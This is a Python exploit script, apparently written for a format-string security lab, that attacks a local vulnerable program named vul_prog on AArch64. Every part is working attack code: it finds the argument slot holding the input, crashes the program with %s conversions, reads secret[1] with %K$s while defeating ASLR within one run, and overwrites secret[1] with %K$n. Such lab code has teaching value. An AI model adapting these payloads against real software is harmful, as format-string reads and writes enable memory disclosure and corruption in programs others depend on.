#!/usr/bin/env python3
# attack.py -- drive the format-string attacks against vul_prog on AArch64.
#
# Why a helper: an AArch64 address ends in zero bytes, so it must sit at the END of
# the payload (after the conversion that names its slot); and when ASLR is left ON
# the heap address changes every run, so the attack must read the address from the
# SAME run it attacks.  Typing raw address bytes at a terminal is impractical, so
# this helper does that plumbing.  You still supply the idea: the arg slot K0 where
# your input lands (find it with %N$p), and which conversion to use.
#
#   ./attack.py probe     # find K0 (the arg slot your input lands in)
#   ./attack.py crash     # Task 1: crash the program (bad pointer deref)
#   ./attack.py leak      # Task 2: read secret[1] via %K$s, with ASLR left ON
#   ./attack.py write     # Task 3: overwrite secret[1] with 10 (0xa) via %K$n
#
# K0 is discovered by a probe run; set K0 below to the slot you found to override.
import subprocess, struct, re, sys

K0 = None            # None -> discover automatically; or set the slot you found

def run_all(stdin_bytes):
    p = subprocess.run(['./vul_prog'], input=stdin_bytes,
                       stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=15)
    return p.returncode, p.stdout

def discover_k0():
    _, out = run_all(b'1\n' + b'BBBBBBBB' + b'|%p'*30 + b'\n')
    for line in out.split(b'\n'):
        if line.startswith(b'BBBBBBBB|'):
            for i, f in enumerate(line.split(b'|')[1:], start=1):
                try:
                    if int(f.strip(), 16) == 0x4242424242424242:
                        return i
                except ValueError:
                    pass
    return None

def payload(spec_fmt, lead, addr, k0):
    # place the 8-byte address at the first slot-aligned offset at or past the
    # conversion; the %K$ names that slot.  lead leading dots set the %n count.
    off = 8
    while True:
        slot = k0 + off // 8
        fmt = ('.'*lead + spec_fmt % slot).encode()
        no = ((len(fmt)+7)//8)*8
        if no == off:
            break
        off = no
    return fmt + b'.'*(off-len(fmt)) + struct.pack('<Q', addr)

def live_attack(spec_fmt, lead):
    # one run: read the secret[1] address THIS run prints (stdbuf keeps it
    # unbuffered so it arrives before the scanf), then feed the matching payload.
    p = subprocess.Popen(['stdbuf', '-o0', './vul_prog'], stdin=subprocess.PIPE,
                         stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    hdr = b''
    while b'decimal integer' not in hdr:
        ch = p.stdout.read(1)
        if not ch:
            break
        hdr += ch
    sys.stdout.buffer.write(hdr); sys.stdout.flush()
    m = re.search(rb"secret\[1\]'s address is (0x[0-9a-fA-F]+)", hdr)
    if not m:
        print('could not read secret[1] address'); p.kill(); return 1
    addr = int(m.group(1), 16)
    k0 = K0 if K0 is not None else discover_k0()
    if not k0:
        print('could not find K0'); p.kill(); return 1
    p.stdin.write(b'1\n' + payload(spec_fmt, lead, addr, k0) + b'\n'); p.stdin.flush()
    try:
        rest = p.stdout.read()
    finally:
        p.wait()
    sys.stdout.buffer.write(rest); sys.stdout.flush()
    return 0

action = sys.argv[1] if len(sys.argv) > 1 else 'leak'
if action == 'probe':
    print('your input lands at arg slot K0 = %s' % discover_k0())
elif action == 'crash':
    rc, out = run_all(b'1\n' + b'%s'*20 + b'\n')
    sys.stdout.buffer.write(out)
    if rc and rc < 0:
        print('Segmentation fault (vul_prog was killed by signal %d)' % (-rc))
elif action == 'leak':
    sys.exit(live_attack('%%%d$s', 0))
elif action == 'write':
    sys.exit(live_attack('%%%d$n', 10))
else:
    print('usage: ./attack.py [probe|crash|leak|write]'); sys.exit(2)
